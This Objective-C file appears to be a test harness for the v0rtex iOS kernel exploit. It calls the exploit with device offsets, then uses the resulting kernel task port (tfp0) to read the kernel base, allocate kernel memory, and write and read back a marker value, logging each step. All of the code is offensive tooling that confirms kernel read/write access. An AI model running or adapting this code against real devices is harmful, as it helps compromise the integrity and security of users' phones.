#import <Foundation/Foundation.h>
#import <mach/mach.h>
#import "v0rtex.h"
#import "offsets.h"

extern kern_return_t mach_vm_read_overwrite(vm_map_t, mach_vm_address_t, mach_vm_size_t, mach_vm_address_t, mach_vm_size_t*);
extern kern_return_t mach_vm_write(vm_map_t, mach_vm_address_t, vm_offset_t, mach_msg_type_number_t);
extern kern_return_t mach_vm_allocate(vm_map_t, mach_vm_address_t*, mach_vm_size_t, int);
extern kern_return_t mach_vm_deallocate(vm_map_t, mach_vm_address_t, mach_vm_size_t);

static kern_return_t v0_cb(task_t tfp0, kptr_t kbase, void *data)
{
    uint32_t magic = 0;
    mach_vm_size_t outsize = 0;
    kern_return_t kr = mach_vm_read_overwrite(tfp0,
        (mach_vm_address_t)kbase, 4, (mach_vm_address_t)&magic, &outsize);
    NSLog(@"V0RTEX-CB tfp0=0x%x kbase=0x%x kr=%d magic=0x%x out=%u",
          (unsigned)tfp0, (unsigned)kbase, (int)kr, magic, (unsigned)outsize);

    mach_vm_address_t addr = 0;
    mach_vm_size_t sz = 0x1000;
    kern_return_t ar = mach_vm_allocate(tfp0, &addr, sz, 1 /*VM_FLAGS_ANYWHERE*/);
    NSLog(@"V0RTEX-KALLOC addr=0x%x kr=%d", (unsigned)addr, (int)ar);
    if (ar == KERN_SUCCESS) {
        uint32_t w = 0x50574e44; /* "DNWP" */
        uint32_t r = 0;
        kern_return_t wr = mach_vm_write(tfp0, addr, (vm_offset_t)&w, 4);
        mach_vm_size_t ro = 0;
        kern_return_t rr = mach_vm_read_overwrite(tfp0, addr, 4,
            (mach_vm_address_t)&r, &ro);
        NSLog(@"V0RTEX-KWRITE addr=0x%x w=0x%x wr=%d rr=%d r=0x%x ro=%u",
              (unsigned)addr, w, (int)wr, (int)rr, r, (unsigned)ro);
        mach_vm_deallocate(tfp0, addr, sz);
    }
    return KERN_SUCCESS;
}

__attribute__((visibility("default"))) int run_v0rtex(void)
{
    offsets_t *off = get_offsets();
    if (!off) { NSLog(@"V0RTEX-NOOFF"); return -1; }
    NSLog(@"V0RTEX-START base=0x%x ver=%s", (unsigned)off->base, off->version);
    kern_return_t kr = v0rtex(off, v0_cb, NULL);
    NSLog(@"V0RTEX-DONE kr=%d", (int)kr);
    return (int)kr;
}
